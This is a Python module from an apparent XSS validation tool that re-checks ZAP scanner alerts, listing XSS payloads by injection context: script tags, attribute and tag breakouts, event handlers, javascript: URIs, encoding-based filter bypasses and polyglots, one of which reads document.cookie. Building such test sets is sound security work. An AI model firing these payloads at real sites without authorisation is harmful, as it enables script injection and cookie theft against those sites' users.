# src/xss_validator/payloads.py
#
# Curated advanced payload set, organized by injection context.
# This is what makes the validator "advanced" beyond ZAP's own single
# payload per alert -- each confirmed alert gets re-tested against all
# of these, across multiple contexts, not just one string.

PAYLOADS = [
    # Category 1: Basic reflected XSS -- plain HTML body context
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",

    # Category 2: Attribute breakout (payload lands inside an attribute value)
    "\"><script>alert(1)</script>",
    "'><script>alert(1)</script>",
    "\" onmouseover=alert(1) x=\"",
    "' onmouseover=alert(1) x='",
    "\"><img src=x onerror=alert(1)>",

    # Category 3: Tag breakout from non-script contexts (textarea/title/style)
    "</textarea><script>alert(1)</script>",
    "</title><script>alert(1)</script>",
    "</style><script>alert(1)</script>",

    # Category 4: Event handlers without a <script> tag (basic filter bypass)
    "<svg/onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>",

    # Category 5: javascript: URI scheme (href/src injection points)
    "javascript:alert(1)",
    "javascript:alert(document.cookie)",

    # Category 6: Case / encoding based filter bypass
    "<ScRiPt>alert(1)</sCriPt>",
    "<script>alert&#40;1&#41;</script>",
    "<img src=x onerror=&#97;lert(1)>",

    # Category 7: Polyglot (attempts to break out of multiple contexts at once)
    "\"><svg><script>alert(1)</script></svg>",
    "'\"><img src=x onerror=alert(1)>",
]
